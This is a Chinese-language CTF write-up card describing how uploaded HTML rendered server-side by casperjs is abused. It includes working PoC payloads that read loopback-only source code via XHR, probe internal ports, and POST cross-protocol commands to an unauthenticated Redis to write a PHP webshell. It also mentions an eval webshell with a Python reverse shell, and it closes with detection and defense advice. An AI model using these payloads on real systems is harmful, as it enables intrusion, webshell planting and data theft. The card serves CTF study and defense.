---
id: ctf-web-casperjs-server-side-js-exec-internal-xhr-redis-webshell
title: 服务端 JS（casperjs）分析上传 HTML：页面 JS 以 127.0.0.1 身份 XHR /get_sourcecode 绕 remote_addr 校验泄源码；<script onload> 探内网端口；JS 用 FormData POST 127.0.0.1:6379 跨协议打 Redis 未授权（先塞 level=low_273eac1c 过 dbfilename 关键字过滤），config set dir/dbfilename 写带 Access-Control-Allow-Origin:* 的 shell.php，再 XHR /shell.php?_=flag.php 读 flag
type: scenario
domain: ctf
path: ctf/web
technique: casperjs-server-side-js-xhr-internal-redis-webshell
tags:
- ctf
- web
- flask
- casperjs
- headless-browser
- ssrf
- redis
- webshell
- cors
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1440
  verified_at: '2026-12-20T21:09:38+08:00'
  notes: 已对照原文与图 13-15 核对：Flask index() 上传 static/upload/<uuid>.html → casperjs 访问 127.0.0.1:80 → A 标签 innerHTML 回显；/get_sourcecode 仅放行 remote_addr==127.0.0.1；run.py 过滤条件 level=low_273eac1c not in content and dbfilename in content.lower() 的逻辑绕过；script onload 端口探测；FormData POST 127.0.0.1:6379 写 shell.php（ACAO 头）读 flag 均与原文一致；卡片无赛事名/题目名/真实 flag 值。dedup 仅自身 duplicate，无 related。
url: /docs/ctf/web/ctf-web-casperjs-server-side-js-exec-internal-xhr-redis-webshell/
draft: false
kb_aliases:
- 服务端 JS 执行 SSRF
- casperjs 爬虫分析 上传 HTML
- XHR 127.0.0.1 绕 remote_addr
- get_sourcecode 源码泄露
- script onload 端口探测
- XHR 跨协议 POST Redis 6379
- Access-Control-Allow-Origin 读跨端口响应
---

## 一句话结论

一个 Flask「在线爬虫单页分析系统」把上传的 HTML 存到 `static/upload/<uuid>.html` 后用 `casperjs`（无头浏览器，跑在服务器上）访问 `http://127.0.0.1:80/upload/<uuid>.html` 并回传页面里 A 标签的 innerHTML：攻击者在 HTML 里放 JS，以 127.0.0.1 身份 XHR `/get_sourcecode`（该接口只放行 `request.remote_addr == '127.0.0.1'`）把源码读进 `<a id="flag">` 的 innerHTML 泄露出来；源码暴露 Redis 线索后，用 `<script src=... onload>` 探内网端口找到 8000，再用 `FormData` 把 Redis 内联命令以 HTTP POST 发给 `127.0.0.1:6379`（跨协议），`config set dir /var/www/html/` + `dbfilename shell.php` + `set` 写 webshell，最后 XHR `/shell.php?_=flag.php` 读 flag（payload 里加 `Access-Control-Allow-Origin:*` 才能跨端口读到响应）。

## 原理

- **服务端执行上传页的 JS**：`index()` 收文件 → `filename = uuid + '.html'` → 存 `static/upload/` → `casperjs casp.js --ignore-ssl-errors=yes --url=http://127.0.0.1:80/upload/<uuid>.html` → 解析 stdout 的 `resourceRequestUrls`，并把页面中 A 标签 innerHTML 作为「分析结果」返回。也就是说上传 HTML 里的 `<script>` 会在服务器上的无头浏览器里执行。
- **只限本机的接口**：`/get_sourcecode` 读取 `run.py` 源码，但 `if request.remote_addr != '127.0.0.1': return 'NOT 127.0.0.1'`；直接访问/伪造 IP 头无效，但页面由 casperjs 从 `127.0.0.1` 访问，页面内 XHR 同为本机来源 → 通过。
  - 泄露通道：`<a href="" id="flag">test</a>` + `xmlhttp.open("GET","http://127.0.0.1:80/get_sourcecode"); ... document.getElementById("flag").innerHTML = xmlhttp.responseText;`，分析结果回显 A 标签 innerHTML 即源码。
- **关键字过滤的逻辑漏洞**：`if 'level=low_273eac1c' not in content and 'dbfilename' in content.lower(): 拒绝`——只要内容里包含 `level=low_273eac1c`（放 HTML 任意位置），后一个 `and` 条件就不成立，含 `dbfilename` 的 Redis payload 可以正常提交。
- **JS 端口探测**：遍历 `ports=[80,81,88,6379,8000,8080,8088]`，为每个端口建 `<script src="http://127.0.0.1:"+port onload=...>`，onload 触发就追加 `PORT OPEN;`——只对 HTTP 类端口有效（6379 是 Redis，`<script>` 加载不会 onload，探不出来但实际开放）；结果见 `80 OPEN; 8000 OPEN;`。
- **跨协议打 Redis**：`xmlhttp.open("POST","http://127.0.0.1:6379")`，`formData.append("0", "flushall\nconfig set dir /var/www/html/\nconfig set dbfilename shell.php\nset 1 \"\n\n<?php ...?>\n\n\"\nsave\nquit")`——Redis 的内联协议按行读命令，HTTP 请求行/头/边界行报错但不影响后续行执行；命令在 `/var/www/html/` 写出 `shell.php`。
- **CORS 读响应**：页面是 `127.0.0.1:80`，webshell 在 `127.0.0.1:8000`（另一 PHP 服务），跨端口 XHR 要读到响应必须响应头带 `Access-Control-Allow-Origin:*`，所以 webshell 写成 `<?php header('Access-Control-Allow-Origin:*'); echo file_get_contents($_GET[_]);?>`；然后 XHR `/shell.php?_=flag.php` 把 flag.php 源码塞进 #flag innerHTML 回显。
- **备选**：把 webshell 换成 `eval($_GET[_]);`，`?_=` 传 python 反弹 shell 代码（原文：bash 反弹不行、python 可以，环境可能限制关键词）。

## 触发条件

- 应用把用户上传的 HTML/JS 交给无头浏览器/爬虫在服务器端渲染（本机回环访问）；
- 存在只依赖 `request.remote_addr == 127.0.0.1` 的敏感接口（源码/管理）；
- 上传内容过滤存在逻辑缺陷（关键字组合可绕过）且不过滤 `dbfilename` 等实际危险内容；
- 内网存在未授权 Redis（6379）与可写的 Web 根目录/可访问的 Web 服务（8000）；
- 需要读跨端口响应时，webshell 能自行加 CORS 头。

## 利用步骤

1. `robots.txt` → `Disallow: /get_sourcecode`；直接访问提示 `NOT 127.0.0.1`，伪造 IP 头无效。
2. 上传 HTML，内嵌 XHR 把 `/get_sourcecode` 的 `responseText` 写进 `<a id="flag">`，提交后分析结果里拿到 `run.py` 源码。
3. 读源码得：casperjs 在服务端渲染、`level=low_273eac1c`/`dbfilename` 过滤条件、Redis 线索、`/get_sourcecode` 的 remote_addr 判断。
4. 上传探端口 HTML（`<script src=127.0.0.1:port onload>`），分析结果得 `80 OPEN; 8000 OPEN;`。
5. 上传 Redis payload HTML（记得带 `level=low_273eac1c`），XHR POST 到 `127.0.0.1:6379` 写 `shell.php`。
6. 上传读取 HTML（XHR GET `http://127.0.0.1:8000/shell.php?_=flag.php` 写进 #flag innerHTML），分析结果得到 `flag.php` 源码/flag。
7. 或换 eval 马 + python 反弹 shell 直接进容器拿 flag。

## PoC

泄露源码：

```html
<a href="" id="flag">test</a>
<script type="text/javascript">
function loadXMLDoc(){
    var xmlhttp;
    if (window.XMLHttpRequest){ xmlhttp=new XMLHttpRequest(); }
    else { xmlhttp=new ActiveXObject("Microsoft.XMLHTTP"); }
    xmlhttp.onreadystatechange=function(){
        if (xmlhttp.readyState==4 && xmlhttp.status==200){
            document.getElementById("flag").innerHTML=xmlhttp.responseText;
        }
    };
    xmlhttp.open("GET","http://127.0.0.1:80/get_sourcecode",true);
    xmlhttp.send();
}
loadXMLDoc();
</script>
```

端口探测：

```html
<a id="result"></a>
<script>
var TagName = document.getElementsByTagName("body")[0];
var ports=[80,81,88,6379,8000,8080,8088];
for(var i in ports){
    var script = document.createElement("script");
    var poc = "data += '" + ports[i] + " OPEN; '; document.getElementById('result').innerHTML = data;";
    script.setAttribute("src","http://127.0.0.1:" + ports[i]);
    script.setAttribute("onload", poc);
    TagName.appendChild(script);
}
</script>
```

Redis 写 webshell（`level=low_273eac1c` 必须在内容里）：

```html
<a href="" id="flag">test</a>
level=low_273eac1c
<script>
var xmlHttp = new XMLHttpRequest();
var formData = new FormData();
formData.append("0","flushall"+"\n"+"config set dir /var/www/html/"+"\n"+"config set dbfilename shell.php"+"\n"+'set 1 "\n\n<?php header(\'Access-Control-Allow-Origin:*\'); echo file_get_contents($_GET[_]);?>\n\n"'+"\n"+"save"+"\n"+"quit");
xmlHttp.open("POST","http://127.0.0.1:6379",true);
xmlHttp.send(formData);
</script>
```

读取 flag：

```html
<a href="" id="flag">test</a>
<script>
var xmlhttp = new XMLHttpRequest();
xmlhttp.onreadystatechange=function(){
    if (xmlhttp.readyState==4 && xmlhttp.status==200)
    { document.getElementById("flag").innerHTML=xmlhttp.responseText; }
};
xmlhttp.open("GET","http://127.0.0.1:8000/shell.php?_=flag.php",true);
xmlhttp.send();
</script>
```

## 变体与关联

- 关联：[[pentest-initial-access-redis-config-dir-dbfilename-shared-volume-webshell]]（Redis 未授权 CONFIG SET dir/dbfilename 写 PHP WebShell 的通用原理卡；本卡是经浏览器 JS + XHR 跨协议触达的变体）。
- 关联：[[ctf-web-x-client-ip-loopback-admin-url-file-scheme-ssrf]]（同样绕 loopback 信任的另一种思路：伪造 IP 头 + URL 抓取 SSRF）。
- 变体：无头浏览器换成 puppeteer/phantomjs/selenium 同构；XHR 换成 fetch；Redis 载荷可用 gopher 风格 RESP 数组（此处用 HTTP POST 内联协议）。
- 变体：webshell 用 `eval($_GET[_]);` + python 反弹；或 `file_put_contents` 再写大马。

## 检测与防御

- 检测：上传 HTML 中出现 `<script src="http://127.0.0.1:`、`XMLHttpRequest`、`127.0.0.1:6379`、`config set dir`、`dbfilename`、`flushall` 等；服务端渲染服务对外发起回环连接（80/6379/8000）。
- 防御：不要让服务端浏览器渲染不受信用户 HTML（或禁用 JS/隔离网络）；只依赖 remote_addr 的接口加鉴权 token；过滤逻辑写对（"命中危险词即拒"而不是组合条件）；Redis 设密码并 bind 内网/禁 CONFIG；容器内最小权限、web 根目录不可写。
